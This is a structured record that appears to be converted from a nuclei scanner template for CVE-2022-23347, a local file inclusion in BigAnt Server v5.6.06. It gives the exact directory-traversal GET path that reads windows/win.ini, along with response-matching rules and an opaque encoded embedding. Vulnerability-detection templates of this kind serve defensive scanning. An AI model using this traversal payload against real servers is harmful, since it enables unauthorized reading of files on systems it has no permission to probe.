# Slot: eafeee65a2bb5303
## Domain
security/nuclei/high

## Invariant
BigAnt Server v5.6.06 - Local File Inclusion

## Context
tags: cve, cve2022, bigant, lfi, bigantsoft, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2022/CVE-2022-23347.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php/Pan/ShareUrl/downloadSharedFile?true_path=../../../../../../windows/win.ini&file_name=win.ini']

## Gate
- word part=body values=['bit app support', 'fonts', 'extensions'] cond=and
- status part=body values=[200] cond=or

## Embedding
9NkA7iPj/f77/BTzEfr9BQMD+fb//Q/47wP79QS/Cvv+AA/4AP8ABwcU8gLu8wT/EAcT7/ULAvgeEfEPDBHTBAUK+ej0CPAQBjEN+gAK/fcE//f57QHwGxP6C/Qd+fcIFwP3f+kA5AISCvblEgMSCQDh+OkN+/QTAwMV/Q0NASIPG+0W9wIIAQMDF/j79PPzBwzuFwb0+BrfEgn9EQLvBwkBAyDy3fsQDPvw9wL/Af7yEfwR7wP6EvDi+AH1COj+6+4J9vTzDO0uDPwQ4/n17PXv+wYEENoN+gsQ+wkM35b++fYA7f0S+AMiDfLw9/kS/vUS+ubqAwr9M/8H6AQbB98QAPUiChD+/v7fG/sM/AT7BRH8Fhnw7AEH/Q4J+PkZBg4BKvL9EvD5BREHBQMBDeP8/AYN/P8WDf7z9fIOCpkHHQ3w/QXp6gby/fb+9BIOBxrvAuk//+sJ7AYCCfoCBvwDDf7/Bv32AvIE+O0J9A/3Afv3CgoNDvP6CAfsGQ3r

## Metadata
- source: marked
- severity: high
